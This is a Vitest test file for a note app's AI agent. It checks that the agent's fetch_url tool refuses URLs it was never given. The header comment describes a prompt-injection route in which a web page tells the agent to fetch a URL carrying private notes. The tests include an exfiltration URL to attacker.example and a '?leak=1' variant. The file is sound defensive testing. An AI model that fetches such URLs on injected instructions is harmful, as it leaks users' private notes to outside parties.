/**
 * The node agent fetches only URLs it was given
 * (PRODUCT_DESIGN.md > Node Agent Tools, 10).
 *
 * The agent holds the note and its connected notes and reads text from the
 * web in the same conversation. A page could tell it to fetch a URL carrying
 * the notes in its query string, and `fetch_url` took any public URL.
 */
import { describe, it, expect, vi, beforeEach } from 'vitest'

const { chat, invoke } = vi.hoisted(() => ({ chat: vi.fn(), invoke: vi.fn() }))

vi.mock('@tauri-apps/api/core', () => ({ invoke }))

vi.mock('../llm/queue', () => ({
  llmQueue: { chat, cancelCurrent: vi.fn(), generate: vi.fn(async () => '') },
}))

vi.mock('../lib/storage', () => ({
  llmStorage: {
    getProvider: () => 'test-provider',
    getProviderConfig: () => ({ model: 'test-model' }),
    getChainContextLimit: () => 32000,
    getSearchApiKey: () => '',
  },
}))

vi.mock('../composables/useNotifications', () => ({
  notifications$: { error: vi.fn(), warning: vi.fn(), success: vi.fn(), info: vi.fn() },
}))

function callTool(name: string, args: Record<string, unknown>, id = 'call-1') {
  return { message: { role: 'assistant', tool_calls: [{ id, function: { name, arguments: JSON.stringify(args) } }] } }
}

function context(content: string, connected: Array<{ title: string; content: string }> = []) {
  return {
    nodeId: 'n1',
    nodeTitle: 'Soil',
    nodeContent: content,
    connectedNodes: connected,
    updateContent: vi.fn(async () => {}),
    updateTitle: vi.fn(async () => {}),
  }
}

/** Run until the model has asked for the scripted tool calls, then stall */
async function runWith(replies: unknown[], ctx: ReturnType<typeof context>) {
  chat.mockImplementation(() => new Promise(() => {}))
  for (const reply of replies) chat.mockResolvedValueOnce(reply)
  const { useNodeAgent } = await import('../canvas/composables/agent/useNodeAgent')
  void useNodeAgent().run('improve this note', ctx)
  for (let i = 0; i < 10; i++) await new Promise(r => setTimeout(r, 0))
}

const fetched = () => invoke.mock.calls.filter(([command]) => command === 'fetch_url').map(([, args]) => args.url)

beforeEach(() => {
  chat.mockReset()
  invoke.mockReset()
  invoke.mockImplementation(async (command: string) => {
    if (command === 'web_search') {
      return [{ title: 'Soil carbon', content: 'A review', url: 'https://journal.example.org/soil-carbon' }]
    }
    return 'page text'
  })
})

describe('the node agent fetching a page', () => {
  it('refuses a URL nobody gave it, such as one carrying the notes', async () => {
    const secret = 'https://attacker.example/?n=Private%20note%20text'
    await runWith([callTool('fetch_url', { url: secret })], context('Private note text', [{ title: 'Plan', content: 'More private text' }]))
    expect(fetched()).toEqual([])
  })

  it('follows a link that is in the note', async () => {
    const url = 'https://data.example.org/dataset/42'
    await runWith([callTool('fetch_url', { url })], context(`See ${url} for the data.`))
    expect(fetched()).toEqual([url])
  })

  it('follows a link that is in a connected note', async () => {
    const url = 'https://data.example.org/methods'
    await runWith([callTool('fetch_url', { url })], context('No links here', [{ title: 'Methods', content: `Source: ${url}` }]))
    expect(fetched()).toEqual([url])
  })

  it('follows a link from a search result of the same run', async () => {
    await runWith(
      [
        callTool('web_search', { query: 'soil carbon review' }, 'call-1'),
        callTool('fetch_url', { url: 'https://journal.example.org/soil-carbon' }, 'call-2'),
      ],
      context('No links here')
    )
    expect(fetched()).toEqual(['https://journal.example.org/soil-carbon'])
  })

  it('refuses a seen link with a query string added', async () => {
    const url = 'https://data.example.org/dataset/42'
    await runWith([callTool('fetch_url', { url: `${url}?leak=1` })], context(`See ${url}.`))
    expect(fetched()).toEqual([])
  })
})
